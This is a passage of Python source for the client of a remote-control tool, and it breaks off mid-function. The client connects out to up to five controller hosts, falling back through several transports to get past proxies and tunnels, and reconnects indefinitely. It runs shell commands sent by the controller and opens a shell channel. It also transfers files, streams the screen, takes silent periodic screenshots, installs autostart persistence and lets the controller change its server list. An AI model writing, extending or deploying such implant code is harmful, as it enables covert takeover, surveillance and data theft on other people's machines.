def _transport_candidates(host, port, scheme):
    """Ordered transport families for an address.

    The first successful family is cached; within HTTP/HTTPS the caller tries
    WebSocket, then a streaming POST, then the half-duplex fallback.
    """
    scheme = (scheme or 'auto').lower()
    if scheme == 'tcp':
        return ['tcp']
    if scheme == 'tls':
        return ['tls']
    if scheme == 'https':
        return ['https']
    if scheme == 'http':
        return ['http']
    preferred = CONNECTION_TYPE if CONNECTION_TYPE in ('tcp', 'http', 'https') else None
    if _looks_like_tunnel_host(host) or port == 443:
        order = ['https', 'http']
    elif port == 80:
        order = ['http', 'https']
    else:
        order = ['tcp', 'tls', 'http', 'https']
    if preferred:
        order = [preferred] + [item for item in order if item != preferred]
    return order


def _cache_key(host, port, scheme):
    return (str(host).lower(), int(port), str(scheme).lower())


def _remember_transport(key, kind):
    with CMON_TRANSPORT_LOCK:
        CMON_TRANSPORT_CACHE['key'] = key
        CMON_TRANSPORT_CACHE['kind'] = kind


def _cached_transport(key):
    with CMON_TRANSPORT_LOCK:
        if CMON_TRANSPORT_CACHE.get('key') == key:
            return CMON_TRANSPORT_CACHE.get('kind')
    return None


def _recv_hello_ack(sock, timeout=TUNNEL_PROBE_TIMEOUT, instance=None):
    """Send the application hello and wait for the controller's end-to-end ack.

    The ack is deliberately sent only after the controller has read our hello.
    That makes it a true proof that a tunnel forwards both directions; a proxy
    that buffers the request body cannot fake it.
    """
    try:
        sock.settimeout(timeout)
    except (AttributeError, OSError):
        pass
    try:
        send_msg(sock, {'type': 'hello', 'env': environment_report(),
                        'instance': instance or INSTANCE_ID,
                        # Ask the controller for one ack per consumed frame.
                        # Older controllers ignore both fields harmlessly.
                        'frame_ack': True})
        # recv_msg() uses select() for its stall timeout, which does not see
        # the Python socket timeout set above.  Pass an absolute deadline so a
        # buffering proxy fails over to the next transport in ~12 s instead of
        # waiting for the generic 300 s stall timeout.
        msg = recv_msg(sock, deadline=time.time() + timeout)
        if not isinstance(msg, dict) or msg.get('type') != 'hello_ack':
            raise TransportNotSupported(
                'controller did not acknowledge the tunnel handshake')
        return msg
    except (socket.timeout, TimeoutError):
        raise TransportNotSupported('tunnel handshake timed out')
    finally:
        try:
            sock.settimeout(None)
        except (AttributeError, OSError):
            pass


def _open_controller_connection(host, port, scheme='auto', role='control',
                                token=None, state=None):
    """Open an automatic transport and complete the application handshake.

    role='control' sends hello/wait-ack so a buffering proxy is detected before
    the main loop trusts the link.  role='shell' authenticates with the token
    issued on the control link; it has its own terminal-size handshake later.
    ``state`` is the link this connection belongs to; per-link features and
    instance ids keep two controllers (or a reconnect) from interfering.
    """
    link = _state_or_default(state)
    key = _cache_key(host, port, scheme)
    candidates = _transport_candidates(host, port, scheme)
    cached = _cached_transport(key)
    if cached and cached in candidates:
        candidates = [cached] + [item for item in candidates if item != cached]
    errors = []
    if role == 'control':
        # Never trust features from a dead control link.  A shell connection
        # must not clear them: a screenshare on the control link may still be
        # running, and future shares need the negotiated frame_ack.
        _set_link_features(None, state=link)
    for family in candidates:
        # Within one HTTP(S) family, try WebSocket first (best through
        # tunnels), then the streaming POST, then the half-duplex fallback,
        # and finally long polling for proxies that buffer whole responses.
        if family in ('http', 'https'):
            use_tls = family == 'https'
            variants = []
            if (os.environ.get('CMON_DISABLE_WS') or '').strip() not in ('1', 'true', 'yes'):
                variants.append(
                    ('websocket', lambda: _ws_connect(
                        host, port, '/shell' if role == 'shell' else '/tunnel',
                        use_tls=use_tls, token=token)))
            if (os.environ.get('CMON_DISABLE_STREAM') or '').strip() not in ('1', 'true', 'yes'):
                variants.append(
                    ('http-stream', lambda: _http_connect(
                        host, port, '/shell' if role == 'shell' else '/tunnel',
                        use_tls=use_tls, token=token)))
            if (os.environ.get('CMON_DISABLE_HALF') or '').strip() not in ('1', 'true', 'yes'):
                variants.append(
                    ('http-half', lambda: _half_connect(
                        host, port, use_tls=use_tls, role=role, token=token)))
            if (os.environ.get('CMON_DISABLE_POLL') or '').strip() not in ('1', 'true', 'yes'):
                variants.append(
                    ('http-poll', lambda: _poll_connect(
                        host, port, use_tls=use_tls, role=role, token=token)))
            cached_variant = _cached_transport(key)
            if cached_variant:
                variants.sort(key=lambda item: item[0] != cached_variant)
        elif family == 'tls':
            def raw_tls():
                sock = _connect_target(host, port)
                try:
                    _tune_socket(sock)
                    sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
                    sock = _wrap_client_tls(sock, host)
                    return _raw_handshake(sock, role, token)
                except Exception:
                    try:
                        sock.close()
                    except OSError:
                        pass
                    raise
            variants = [('tls', raw_tls)]
        else:
            def raw_tcp():
                sock = _connect_target(host, port)
                try:
                    _tune_socket(sock)
                    return _raw_handshake(sock, role, token)
                except Exception:
                    try:
                        sock.close()
                    except OSError:
                        pass
                    raise
            variants = [('tcp', raw_tcp)]
        for variant, factory in variants:
            sock = None
            try:
                sock = factory()
                if role == 'control':
                    ack = _recv_hello_ack(sock, instance=link.instance_id)
                    _set_link_features(ack, state=link)
                _remember_transport(key, variant)
                return sock, family, variant
            except Exception as e:
                errors.append('{}: {}'.format(variant, e))
                if sock is not None:
                    try:
                        sock.close()
                    except OSError:
                        pass
                continue
    raise TransportNotSupported('; '.join(errors) or 'no transport succeeded')


def _raw_handshake(sock, role, token=None):
    """CMON2 marker for raw TCP/TLS, with the shell token when needed."""
    if role == 'shell':
        if not token:
            raise TransportNotSupported('shell token is missing')
        line = 'CMON2 SHELL {}\n'.format(token).encode('ascii', 'ignore')
    else:
        line = CMON_MAGIC
    sock.settimeout(HTTP_HANDSHAKE_TIMEOUT)
    sock.sendall(line)
    # Read in one bounded chunk instead of one syscall per byte.  The
    # acknowledgement is a single short line; the old recv(1) loop paid a
    # syscall per character during every TCP/TLS connect.
    data = bytearray()
    while b'\n' not in data:
        chunk = sock.recv(512)
        if not chunk:
            raise TransportNotSupported('controller closed during CMON2 handshake')
        data += chunk
        if len(data) > 512:
            raise TransportNotSupported('CMON2 acknowledgement is too long')
    if not data.startswith(CMON_ACK.strip()):
        raise TransportNotSupported('unexpected CMON2 acknowledgement: {!r}'.format(
            bytes(data)))
    sock.settimeout(None)
    return sock


# ---------------------------------------------------------------------------
# Multiple controllers (multiple_server.txt)
#
# One client process keeps a full, independent link to every configured
# server.  Each link owns a LinkState; the helpers above take an optional
# state so the same code serves one controller or five without sharing locks,
# request ids, cd, cancels or transfers.
# ---------------------------------------------------------------------------

SERVER_SCHEMES = ('auto', 'http', 'https', 'tcp', 'tls')
ACTIVE_MANAGER = None


class ClientLink:
    """A control socket plus the LinkState that owns it.

    Feature code still takes one ``conn`` argument.  Delegating every socket
    operation to the real object keeps select()/recv/send, TLS and the HTTP
    tunnel classes working unchanged, while ``conn.state`` gives shared
    helpers the right per-controller locks and maps.
    """
    __slots__ = ('_sock', 'state')

    def __init__(self, sock, state):
        object.__setattr__(self, '_sock', sock)
        object.__setattr__(self, 'state', state)

    def __getattr__(self, name):
        return getattr(self._sock, name)


def _server_config_path():
    """Where the persistent server list lives (cross-platform)."""
    override = (os.environ.get('CMON_SERVERS') or '').strip()
    if override:
        return os.path.abspath(os.path.expanduser(override))
    if os.name == 'nt':
        base = (os.environ.get('APPDATA') or '').strip()
        if not base:
            base = os.path.join(os.path.expanduser('~'), 'AppData', 'Roaming')
        return os.path.join(base, 'cmon', 'servers.json')
    base = (os.environ.get('XDG_CONFIG_HOME') or '').strip()
    if not base:
        base = os.path.join(os.path.expanduser('~'), '.config')
    return os.path.join(base, 'cmon', 'servers.json')


def _validate_server_host(host):
    if not host:
        raise ValueError('server address is empty')
    if len(host) > 255:
        raise ValueError('server address is too long')
    if any(ch in host for ch in ' \t\r\n/\\@?#') or '\x00' in host:
        raise ValueError('invalid server address')
    canonical = _normalize_server_host(host)
    # A DNS name cannot start or end with a hyphen, and '.', '..' or '[]'
    # collapse to an empty identity that would break the duplicate/self
    # checks (and would be happily added under the empty key).
    if (not canonical or canonical.startswith('-')
            or canonical.endswith('-')):
        raise ValueError('invalid server address')
    return host


def _make_server_entry(scheme, host, port=None, require_port=False):
    """Normalize one server_add/config entry.

    Accepts the scheme separately (the normal command) or a pasted URL in
    ``host``.  The host is the identity used for duplicate/self checks; the
    scheme and port are connection details only.
    """
    scheme = str(scheme or 'auto').strip().lower()
    while scheme.startswith('-'):
        scheme = scheme[1:]
    scheme = {'ws': 'http', 'wss': 'https'}.get(scheme, scheme)
    if scheme not in SERVER_SCHEMES:
        raise ValueError('unknown server scheme {!r}'.format(scheme))

    raw = str(host or '').strip()
    if not raw:
        raise ValueError('server address is empty')
    if '://' in raw:
        raw_scheme = raw.split('://', 1)[0].strip().lower()
        if scheme != 'auto' and raw_scheme != scheme:
            raise ValueError('address scheme {} does not match --{}'.format(
                raw_scheme, scheme))
        parsed_host, parsed_port, parsed_scheme = _parse_address(raw, port)
        if scheme == 'auto':
            scheme = parsed_scheme
    elif scheme == 'auto':
        parsed_host, parsed_port, parsed_scheme = _parse_address(raw, port)
        scheme = parsed_scheme
    else:
        # _parse_address knows tcp/tls/http/https and applies the right
        # default port when the address has none.
        parsed_host, parsed_port, _parsed_scheme = _parse_address(
            '{}://{}'.format(scheme, raw), port)

    if require_port and scheme in ('tcp', 'tls') and port is None:
        tail = raw.rsplit(']', 1)[-1] if raw.startswith('[') else raw
        if ':' not in tail:
            raise ValueError('a port is required for {}'.format(scheme))

    try:
        parsed_port = int(parsed_port)
    except (TypeError, ValueError):
        raise ValueError('invalid server port')
    if not 1 <= parsed_port <= 65535:
        raise ValueError('invalid server port')
    _validate_server_host(parsed_host)
    return {'scheme': scheme, 'host': parsed_host, 'port': parsed_port}


def _server_display(entry):
    scheme = str((entry or {}).get('scheme') or 'auto').lower()
    host = str((entry or {}).get('host') or '')
    try:
        port = int((entry or {}).get('port') or 0)
    except (TypeError, ValueError):
        port = 0
    hostpart = ('[{}]'.format(host)
                if ':' in host and not host.startswith('[') else host)
    if scheme in ('http', 'https') and port == _default_port_for_scheme(scheme):
        return '{}://{}'.format(scheme, hostpart)
    if scheme in ('http', 'https', 'tcp', 'tls'):
        return '{}://{}:{}'.format(scheme, hostpart, port)
    return '{}:{}'.format(hostpart, port)


def _default_servers():
    """DEFAULT_IP1..5, skipping empty/invalid placeholders, max five."""
    entries = []
    seen = set()
    for raw in (DEFAULT_IP1, DEFAULT_IP2, DEFAULT_IP3, DEFAULT_IP4, DEFAULT_IP5):
        raw = (raw or '').strip()
        if not raw:
            continue
        try:
            entry = _make_server_entry('auto', raw)
        except (ValueError, OSError):
            continue
        key = _server_key(entry)
        if key and key not in seen:
            seen.add(key)
            entries.append(entry)
        if len(entries) >= MAX_SERVERS:
            break
    if not entries:
        try:
            entries.append(_make_server_entry('auto', DEFAULT_IP))
        except (ValueError, OSError):
            pass
    return entries


def _load_servers(path=None):
    """Return the saved list, [] for an empty list, or None if unusable."""
    path = path or _server_config_path()
    try:
        with open(path, 'r', encoding='utf-8') as f:
            data = json.load(f)
    except (OSError, ValueError, TypeError):
        return None
    raw = data.get('servers') if isinstance(data, dict) else data
    if not isinstance(raw, list):
        return None
    entries = []
    seen = set()
    for item in raw:
        try:
            if isinstance(item, str):
                entry = _make_server_entry('auto', item)
            elif isinstance(item, dict):
                entry = _make_server_entry(
                    item.get('scheme') or item.get('transport') or 'auto',
                    item.get('host') or item.get('ip') or item.get('address'),
                    item.get('port'))
            else:
                continue
        except (ValueError, OSError):
            continue
        key = _server_key(entry)
        if not key or key in seen:
            continue
        seen.add(key)
        entries.append(entry)
        if len(entries) >= MAX_SERVERS:
            break
    return entries


def _save_servers(entries, path=None):
    """Atomically save the list.  Returns (ok, error_text)."""
    path = path or _server_config_path()
    try:
        parent = os.path.dirname(os.path.abspath(path))
        os.makedirs(parent, exist_ok=True)
        payload = json.dumps({'version': 1,
                              'servers': [dict(entry) for entry in entries]},
                             indent=2) + '\n'
        fd, tmp = tempfile.mkstemp(prefix='.servers-', suffix='.json',
                                   dir=parent)
        try:
            with os.fdopen(fd, 'w', encoding='utf-8') as f:
                f.write(payload)
                f.flush()
                os.fsync(f.fileno())
            if os.name != 'nt':
                try:
                    os.chmod(tmp, 0o600)
                except OSError:
                    pass
            os.replace(tmp, path)
        except Exception:
            try:
                os.remove(tmp)
            except OSError:
                pass
            raise
        return True, ''
    except Exception as e:
        return False, str(e)


class ServerManager:
    """Owns the server list, the config file and one link thread per server."""

    def __init__(self, entries, persistent=False, config_path=None):
        self.lock = threading.RLock()
        self.states = {}
        self.stop = threading.Event()
        self.persistent = bool(persistent)
        self.config_path = config_path or _server_config_path()
        self._config_stamp = self._stat_stamp() if self.persistent else None
        for entry in entries:
            if len(self.states) >= MAX_SERVERS:
                break
            key = _server_key(entry)
            if key and key not in self.states:
                self.states[key] = LinkState(entry)
        if not self.states:
            for entry in _default_servers():
                key = _server_key(entry)
                if key and key not in self.states:
                    self.states[key] = LinkState(entry)

    def _stat_stamp(self):
        try:
            st = os.stat(self.config_path)
            return (st.st_mtime_ns, st.st_size)
        except OSError:
            return None

    def _entries_locked(self):
        return [state.entry for state in self.states.values()]

    def start(self):
        with self.lock:
            for state in list(self.states.values()):
                self._start_locked(state)

    def _start_locked(self, state):
        if state.thread is not None and state.thread.is_alive():
            return
        state.stop_event.clear()
        state.exited.clear()
        thread = threading.Thread(
            target=_serve_connection, args=(state,),
            name='link-{}'.format(state.entry.get('host') or '?'),
            daemon=True)
        state.thread = thread
        thread.start()

    def _save_locked(self):
        if not self.persistent:
            return True, ''
        ok, err = _save_servers(self._entries_locked(), self.config_path)
        if ok:
            self._config_stamp = self._stat_stamp()
        return ok, err

    def add_server(self, scheme, host, port, requester):
        try:
            entry = _make_server_entry(scheme, host, port, require_port=True)
        except (ValueError, OSError) as e:
            return False, '[!] {}'.format(e)
        key = _server_key(entry)
        with self.lock:
            if any(_server_key(state.entry) == key
                   for state in self.states.values()):
                return False, '[!] this ip address is already in the list'
            if len(self.states) >= MAX_SERVERS:
                return False, '[!] all 5 ip address filled'
            state = LinkState(entry)
            self.states[key] = state
            saved, err = self._save_locked()
            self._start_locked(state)
            note = '' if saved else ' (not saved: {})'.format(err)
            return True, '[+] server added: {} ({}/{} filled){}'.format(
                _server_display(entry), len(self.states), MAX_SERVERS, note)

    def remove_server(self, host, requester):
        raw_host = str(host or '').strip()
        if not raw_host:
            return False, '[!] server address is empty'
        try:
            parsed_host, _port, _scheme = _parse_address(raw_host)
            req_key = _normalize_server_host(parsed_host)
        except (ValueError, OSError):
            req_key = _normalize_server_host(raw_host)
        if not req_key:
            return False, '[!] server address is empty'
        with self.lock:
            found_key = None
            for key in self.states:
                if key == req_key:
                    found_key = key
                    break
            if found_key is None:
                return False, '[!] this ip address is not in the list'
            if len(self.states) <= 1:
                return False, '[!] only 1 ip remain - it cannot be removed'
            if requester is not None and found_key == requester.key:
                return False, '[!] you cannot remove your own server ip'
            state = self.states.pop(found_key)
            saved, err = self._save_locked()
            self._stop_locked(state)
            note = '' if saved else ' (not saved: {})'.format(err)
            return True, '[+] server removed: {} ({} filled){}'.format(
                _server_display(state.entry), len(self.states), note)

    def _stop_locked(self, state):
        state.stop_event.set()
        sock = state.sock
        if sock is not None:
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
                sock.close()
            except OSError:
                pass

    def list_servers(self, requester=None):
        with self.lock:
            items = list(self.states.values())
            lines = ['servers ({}/{}):'.format(len(items), MAX_SERVERS)]
            for index, state in enumerate(items, 1):
                marks = []
                if requester is not None and state.key == requester.key:
                    marks.append('this controller')
                if (state.exited.is_set()
                        or (state.thread is not None
                            and state.thread.ident is not None
                            and not state.thread.is_alive())):
                    marks.append('stopped')
                suffix = '  [{}]'.format(', '.join(marks)) if marks else ''
                lines.append('  {}. {}{}'.format(
                    index, _server_display(state.entry), suffix))
            return '[+] ' + '\n'.join(lines)

    def persist(self):
        """Save this run's list and install a no-target autostart entry."""
        with self.lock:
            entries = self._entries_locked()
            saved, err = _save_servers(entries, self.config_path)
            if saved:
                self._config_stamp = self._stat_stamp()
            # A read-only home must not leave the autostart pointing at a
            # config file that could not be written.  With one server the
            # direct-target mode is an exact fallback.
            fallback = (dict(entries[0])
                        if (not saved and len(entries) == 1) else None)
        if saved or fallback is None:
            report = install_autostart('', '', silent=True)
        else:
            host = str(fallback.get('host') or '')
            if ':' in host and not host.startswith('['):
                host = '[{}]'.format(host)      # bare IPv6 in a CLI argument
            report = install_autostart(host, fallback.get('port') or '',
                                       silent=True)
        if saved:
            report += '\n[i] Server list: {}'.format(self.config_path)
        elif fallback is not None:
            report += ('\n[!] Could not save the server list: {}\n'
                       '[i] Autostart uses the single server directly.'
                       .format(err))
        else:
            report += ('\n[!] Could not save the server list: {}\n'
                       '[!] Autostart falls back to the built-in defaults.'
                       .format(err))
        return report

    def _reload_if_changed(self):
        if not self.persistent:
            return
        # Hold the lock across stat + load + reconcile.  A concurrent add or
        # remove saves and stamps under the same lock, so a reload can never
        # resurrect a just-removed server from a snapshot taken before it.
        with self.lock:
            stamp = self._stat_stamp()
            if stamp is None or stamp == self._config_stamp:
                return
            entries = _load_servers(self.config_path)
            if not entries:
                # An unreadable or intentionally empty file must not leave the
                # client with nothing to connect to; keep the current list.
                self._config_stamp = stamp
                return
            wanted = {}
            for entry in entries:
                key = _server_key(entry)
                if key and key not in wanted:
                    wanted[key] = entry
            for key, old in list(self.states.items()):
                if key not in wanted:
                    del self.states[key]
                    self._stop_locked(old)
            for key, entry in wanted.items():
                state = self.states.get(key)
                if state is None:
                    state = LinkState(entry)
                    self.states[key] = state
                    self._start_locked(state)
                    continue
                changed = _server_display(state.entry) != _server_display(entry)
                dead = (state.thread is None
                        or (state.thread.ident is not None
                            and not state.thread.is_alive()))
                if changed or (dead and not state.exited.is_set()):
                    # Never reuse a LinkState whose old thread may still be
                    # cleaning up: its finally block could close the new socket
                    # or cancel the new link's jobs.  A fresh state is cheap.
                    self._stop_locked(state)
                    fresh = LinkState(entry)
                    self.states[key] = fresh
                    self._start_locked(fresh)
            self._config_stamp = stamp

    def shutdown(self):
        with self.lock:
            states = list(self.states.values())
        for state in states:
            state.stop_event.set()
            sock = state.sock
            if sock is not None:
                try:
                    sock.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
                try:
                    sock.close()
                except OSError:
                    pass
        for state in states:
            thread = state.thread
            if (thread is not None and thread.ident is not None
                    and thread is not threading.current_thread()):
                thread.join(1.5)

    def wait(self):
        """Run until every link thread has ended; then wait for upex apps."""
        try:
            while not self.stop.is_set():
                with self.lock:
                    alive = any(
                        state.thread is not None and state.thread.is_alive()
                        for state in self.states.values())
                if not alive:
                    break
                self._reload_if_changed()
                self.stop.wait(0.5)
        finally:
            self.shutdown()
        _wait_persistent_jobs()


def _cleanup_link(state, sock):
    """Retire one link without touching any other controller's work."""
    for action in (
            lambda: _cancel_all_jobs('controller disconnected',
                                     include_persistent=False, state=state),
            lambda: stop_stream(wait=0.5, state=state),
            lambda: stop_shell(state=state),
            lambda: _abort_outgoing_transfers(state=state),
            lambda: _abort_incoming_transfers(state=state)):
        try:
            action()
        except Exception:
            pass
    if sock is not None:
        try:
            sock.shutdown(socket.SHUT_RDWR)     # wakes a parked send/recv
        except OSError:
            pass
        try:
            sock.close()
        except OSError:
            pass
    if state.sock is sock:
        state.sock = None


def _serve_connection(state):
    """Connect, serve and reconnect one controller until stopped or exited."""
    entry = state.entry
    display = _server_display(entry)
    failures = 0
    while not state.stop_event.is_set() and not state.exited.is_set():
        sock = None
        # Keep trying until the controller is up, so the start order does not
        # matter.  Only stop/remove or a controller 'exit' ends this link.
        while not state.stop_event.is_set():
            try:
                raw, _family, transport_label = _open_controller_connection(
                    entry.get('host'), int(entry.get('port') or 0),
                    entry.get('scheme') or 'auto', state=state)
                sock = ClientLink(raw, state)
                sock.settimeout(None)
                state.transport = transport_label
                failures = 0
                break
            except Exception as e:
                failures += 1
                if failures == 1 or failures % 10 == 0:
                    print("[!] {} not reachable - {}; retrying every {}s...".format(
                        display, _connect_error_hint(e), RETRY_DELAY))
                if state.stop_event.wait(RETRY_DELAY):
                    return
        if sock is None:
            return
        # Publish the socket BEFORE the stop check: a concurrent server_remove
        # or shutdown either sees this socket and closes it, or sets stop_event
        # first and this check catches it.  Without this ordering the removal
        # could read state.sock as None and leave this link running.
        state.sock = sock
        if state.stop_event.is_set():
            try:
                sock.close()
            except OSError:
                pass
            if state.sock is sock:
                state.sock = None
            return
        state.ever_connected = True
        print("[+] Connected to {} using {} (automatic transport)".format(
            display, state.transport))
        try:
            _tune_socket(sock)  # fast reconnect when this controller dies
        except OSError:
            pass

        stop = False
        _clear_deferred(state=state)        # nothing left from a dead session
        with state.canceled_lock:
            state.canceled.clear()
        try:
            stop = _receive_loop(state, sock)
        except OSError as e:
            if not state.stop_event.is_set():
                print("[!] {} connection error: {}. Reconnecting...".format(
                    display, e))
        except Exception as e:              # never let one bad message kill us
            if not state.stop_event.is_set():
                print("[!] {} unexpected error: {}. Reconnecting...".format(
                    display, e))
        finally:
            _cleanup_link(state, sock)

        if stop:
            # 'exit session' ends this controller's link, not the others.
            state.exited.set()
            return
        # A peer that accepts and immediately drops must not be hammered.
        if state.stop_event.wait(RETRY_DELAY):
            return


def _receive_loop(state, sock):
    """Serve one live controller.  Returns True when it requested 'exit'."""
    while True:
        if state.deferred:
            # Requests read while a command was running - in order.
            msg = _pop_deferred(state=state)
        else:
            msg = recv_msg(sock)
        if msg is None:                     # controller closed the connection
            print("[!] {} closed the connection. Reconnecting...".format(
                _server_display(state.entry)))
            return False

        mtype = msg.get('type')
        req_id = msg.get('id')
        if req_id is not None and not _valid_req_id(req_id):
            req_id = None           # hostile JSON cannot break cancel bookkeeping

        if mtype == 'frame_ack':
            # Screen-share credit.  Handled before deferral: a delayed ack
            # would defeat the whole flow-control scheme.
            _note_frame_ack(msg, state=state)
            continue

        # The controller stopped this request (Ctrl+Z / 'stop') before we got
        # to it: answer and move on instead of running it.  Link management
        # and transfer framing are never dropped this way.
        if mtype not in ('exit', 'hello', 'cancel', 'cmd_kill',
                         'screenshare_stop', 'transfer_begin',
                         'transfer_entries', 'transfer_file_begin',
                         'transfer_chunk', 'transfer_file_end',
                         'transfer_abort', 'transfer_end',
                         'server_add', 'server_remove', 'server_list',
                         'persist', 'unpersist') \
                and _is_canceled(req_id, state=state):
            why = _forget_canceled(req_id, state=state) or 'Ctrl+Z'
            if mtype == 'search':
                send_msg(sock, {'type': 'search_done', 'id': req_id,
                                'exit_code': 130})
            else:
                send_msg(sock, {'type': 'output', 'id': req_id,
                                'data': '[client] canceled ({})'.format(why)})
            continue

        if mtype == 'exit':
            stop_stream(wait=0.5, state=state)
            # A running upex app is persistent: it keeps running even though
            # this controller session is ending.  Other commands die with it.
            _cancel_all_jobs('exit', include_persistent=False, state=state)
            try:
                send_msg(sock, {'type': 'output', 'id': req_id,
                                'data': '[client] shutting down'})
            except OSError:
                pass
            return True

        if mtype == 'cmd':
            command = msg.get('data', '')
            if not isinstance(command, str):
                send_msg(sock, {'type': 'error', 'id': req_id,
                                'data': 'cmd: data must be text'})
                continue
            if not command.strip():
                continue

            cd_result = change_dir(command, state.current_dir, state=state)
            if cd_result is not None:
                state.current_dir, output = cd_result
                send_msg(sock, {'type': 'output', 'id': req_id,
                                'data': output if output is not None else '[no output]'})
                continue

            # Run in a worker so this receive loop stays free: this controller
            # can background it (Ctrl+B) and send more work while it runs.
            _start_job(sock, req_id, _cmd_job,
                       (sock, command, state.current_dir, req_id), 'cmd')
            continue

        if mtype == 'search':
            _start_job(sock, req_id, _search_job,
                       (sock, msg, state.current_dir, req_id), 'search')
            continue

        if mtype == 'upex':
            # persist=True: this app keeps running when its controller exits,
            # the link drops, or the session is ended.  Only an explicit
            # Ctrl+Z / 'stop' / 'cancel' stops it.
            _start_job(sock, req_id, _upex_job,
                       (sock, msg, state.current_dir, req_id),
                       'upex', persist=True)
            continue

        if mtype in ('cmd_kill', 'cancel'):
            why = msg.get('why') or 'Ctrl+Z'
            job = None
            if _valid_req_id(req_id):
                with state.jobs_lock:
                    job = state.jobs.get(req_id)
            if job is not None:
                # A cmd/upex/screenshot is running in a worker.
                _cancel_job(job, why)
            elif mtype == 'cmd_kill':
                # Older controller without a request id: stop them all.
                _cancel_all_jobs(why, state=state)
            else:
                # Not started yet: remember it so the loop skips it.
                _mark_canceled(req_id, why, state=state)
                key = _incoming_key(req_id)
                transfer = state.incoming.get(key) if key is not None else None
                if transfer is not None:
                    # Keep consuming until transfer_end so the byte stream
                    # stays aligned, but discard the open file.
                    transfer.abort({'reason': why})
                # A download runs in its own worker so this message can stop
                # it before another chunk is sent.
                _outgoing_cancel(req_id, state=state)
            continue

        if mtype == 'download':
            _serve_download_request(sock, msg, req_id, state.current_dir)
            continue

        if mtype in ('transfer_begin', 'transfer_entries',
                     'transfer_file_begin', 'transfer_chunk',
                     'transfer_file_end', 'transfer_abort',
                     'transfer_end'):
            _handle_transfer_message(sock, msg, req_id, state.current_dir)
            continue

        if mtype == 'upload':
            # Never trust the controller's path: a name such as
            # '..\\..\\evil.dll' is traversal on Windows, and an absolute
            # path would escape the current directory.
            raw_name = str(msg.get('name') or 'uploaded.bin').replace('\\', '/')
            name = os.path.basename(raw_name).replace('\x00', '_')
            if name in ('', '.', '..'):
                name = 'uploaded.bin'
            if os.name == 'nt':
                # Windows device names and alternate data streams are not
                # ordinary files: CON/NUL open devices, and ':' selects an ADS.
                stem = name.split('.', 1)[0].rstrip(' .').upper()
                reserved = ({'CON', 'PRN', 'AUX', 'NUL'}
                            | {'COM{}'.format(i) for i in range(1, 10)}
                            | {'LPT{}'.format(i) for i in range(1, 10)})
                if stem in reserved or ':' in name:
                    name = '_' + name.replace(':', '_')
                name = name.rstrip(' .') or 'uploaded.bin'
            dest = os.path.join(state.current_dir, name)
            try:
                encoded = msg.get('data', '')
                if not isinstance(encoded, str):
                    raise ValueError('upload data is not text')
                decoded_size = (len(encoded) * 3) // 4
                if decoded_size > MAX_MSG:
                    raise ValueError('legacy upload exceeds one protocol '
                                     'message; use the streamed transfer')
                data = base64.b64decode(encoded, validate=True)
                if len(data) > MAX_MSG:
                    raise ValueError('legacy upload exceeds one protocol '
                                     'message; use the streamed transfer')
                fd, tmp_path = tempfile.mkstemp(prefix='.upload-',
                                                dir=state.current_dir)
                try:
                    with os.fdopen(fd, 'wb') as f:
                        f.write(data)
                    # os.replace is atomic and replaces a pre-existing symlink
                    # instead of following it to another file.
                    os.replace(tmp_path, dest)
                except Exception:
                    try:
                        os.remove(tmp_path)
                    except OSError:
                        pass
                    raise
                send_msg(sock, {'type': 'output', 'id': req_id,
                                'data': 'Saved to {} ({} bytes)'.format(
                                    dest, len(data))})
            except Exception as e:
                send_msg(sock, {'type': 'error', 'id': req_id,
                                'data': 'upload failed: {}'.format(e)})
            continue

        if mtype == 'screenshot':
            # Also off the receive loop: a slow capture must not stop this
            # controller from typing the next command.
            _start_job(sock, req_id, _screenshot_job,
                       (sock, req_id), 'screenshot')
            continue

        if mtype in ('server_add', 'server_remove', 'server_list'):
            manager = ACTIVE_MANAGER
            if manager is None:
                text = '[!] the server list is not available'
            elif mtype == 'server_add':
                _ok, text = manager.add_server(msg.get('scheme'),
                                               msg.get('host'),
                                               msg.get('port'), state)
            elif mtype == 'server_remove':
                _ok, text = manager.remove_server(msg.get('host'), state)
            else:
                text = manager.list_servers(state)
            send_msg(sock, {'type': 'output', 'id': req_id, 'data': text})
            continue

        if mtype == 'persist':
            try:
                manager = ACTIVE_MANAGER
                if manager is not None:
                    report = manager.persist()
                else:
                    host = str(state.entry.get('host') or '')
                    if ':' in host and not host.startswith('['):
                        host = '[{}]'.format(host)
                    report = install_autostart(
                        host, state.entry.get('port') or '')
            except Exception as e:
                report = 'persist failed: {}'.format(e)
            send_msg(sock, {'type': 'output', 'id': req_id, 'data': report})
            continue

        if mtype == 'unpersist':
            try:
                report = remove_autostart()
            except Exception as e:
                report = 'unpersist failed: {}'.format(e)
            send_msg(sock, {'type': 'output', 'id': req_id, 'data': report})
            continue

        if mtype == 'screenshare':
            # One share per link: stop this link's previous one, then stream
            # in a thread so commands keep working while its screen is live.
            stop_stream(state=state)
            stream_stop = threading.Event()
            stream_thread = threading.Thread(
                target=_stream_worker,
                args=(sock, msg.get('fps'), stream_stop, req_id),
                name='screenshare', daemon=True)
            with state.stream_lock:
                state.stream['stop'] = stream_stop
                state.stream['thread'] = stream_thread
                state.stream['id'] = req_id
            print('[+] Screen share started ({} fps)'.format(
                msg.get('fps') or SCREEN_DEFAULT_FPS))
            try:
                stream_thread.start()
            except Exception as e:
                # A thread that never started must not leave the link
                # thinking a share is running (which blocked later shares).
                with state.stream_lock:
                    state.stream['stop'] = None
                    state.stream['thread'] = None
                    state.stream['id'] = None
                send_msg(sock, {'type': 'error', 'id': req_id,
                                'data': 'screenshare: {}'.format(e)})
            continue

        if mtype == 'screenshot_render':
            # One silent capture every N seconds, shown in the controller's
            # browser exactly like a live share.  Same frame/ack/viewer
            # machinery; only the pace is an interval instead of an fps.
            stop_stream(state=state)
            stream_stop = threading.Event()
            raw_interval = _render_interval(msg.get('interval'))
            stream_thread = threading.Thread(
                target=_stream_worker,
                args=(sock, None, stream_stop, req_id, raw_interval),
                name='screenshot-render', daemon=True)
            with state.stream_lock:
                state.stream['stop'] = stream_stop
                state.stream['thread'] = stream_thread
                state.stream['id'] = req_id
            print('[+] Screenshot render started (every {:g}s)'.format(
                raw_interval))
            try:
                stream_thread.start()
            except Exception as e:
                with state.stream_lock:
                    state.stream['stop'] = None
                    state.stream['thread'] = None
                    state.stream['id'] = None
                send_msg(sock, {'type': 'error', 'id': req_id,
                                'data': 'screenshot render: {}'.format(e)})
            continue

        if mtype == 'screenshare_stop':
